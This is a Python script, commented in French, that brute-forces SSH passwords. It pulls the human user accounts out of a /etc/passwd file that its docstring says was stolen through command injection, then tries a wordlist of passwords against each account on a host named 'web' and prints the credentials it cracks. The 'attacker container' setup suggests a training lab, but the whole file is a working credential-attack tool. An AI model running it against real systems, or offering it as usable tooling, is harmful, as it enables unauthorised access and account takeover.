#!/usr/bin/env python3
"""Brute force SSH à partir des comptes récupérés dans /etc/passwd.

Usage (depuis le conteneur attaquant) :
    python3 /scripts/brute_ssh.py passwd.txt
où passwd.txt contient le /etc/passwd obtenu par l'injection de commande.

Options :
    --host  cible SSH          (défaut : web)
    --port  port SSH           (défaut : 22)
    --wordlist  liste de mots de passe (défaut : /scripts/passwords.txt)
"""
import argparse
import sys
import paramiko


def utilisateurs_depuis_passwd(chemin):
    """Garde les comptes « humains » : uid >= 1000 et shell interactif."""
    users = []
    with open(chemin, encoding="utf-8", errors="ignore") as f:
        for ligne in f:
            parts = ligne.strip().split(":")
            if len(parts) < 7:
                continue
            nom, _, uid, _, _, _, shell = parts[:7]
            if uid.isdigit() and int(uid) >= 1000 and shell.endswith(("sh", "bash")):
                users.append(nom)
    return users


def tente(host, port, user, mdp):
    cli = paramiko.SSHClient()
    cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        cli.connect(host, port=port, username=user, password=mdp,
                    timeout=4, banner_timeout=4, auth_timeout=4,
                    allow_agent=False, look_for_keys=False)
        cli.close()
        return True
    except paramiko.AuthenticationException:
        return False
    except Exception as e:                       # réseau, refus, etc.
        print(f"  ! {user}: {e}", file=sys.stderr)
        return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("passwd", help="fichier /etc/passwd récupéré")
    ap.add_argument("--host", default="web")
    ap.add_argument("--port", type=int, default=22)
    ap.add_argument("--wordlist", default="/scripts/passwords.txt")
    args = ap.parse_args()

    users = utilisateurs_depuis_passwd(args.passwd)
    with open(args.wordlist, encoding="utf-8") as f:
        mots = [m.strip() for m in f if m.strip()]

    print(f"[*] Cible {args.host}:{args.port}")
    print(f"[*] {len(users)} utilisateur(s) : {', '.join(users)}")
    print(f"[*] {len(mots)} mot(s) de passe à tester\n")

    trouves = []
    for user in users:
        for mdp in mots:
            if tente(args.host, args.port, user, mdp):
                print(f"[+] TROUVÉ  {user} : {mdp}")
                trouves.append((user, mdp))
                break
        else:
            print(f"[-] {user} : aucun mot de passe trouvé")

    print(f"\n[*] Terminé : {len(trouves)} compte(s) compromis.")


if __name__ == "__main__":
    main()
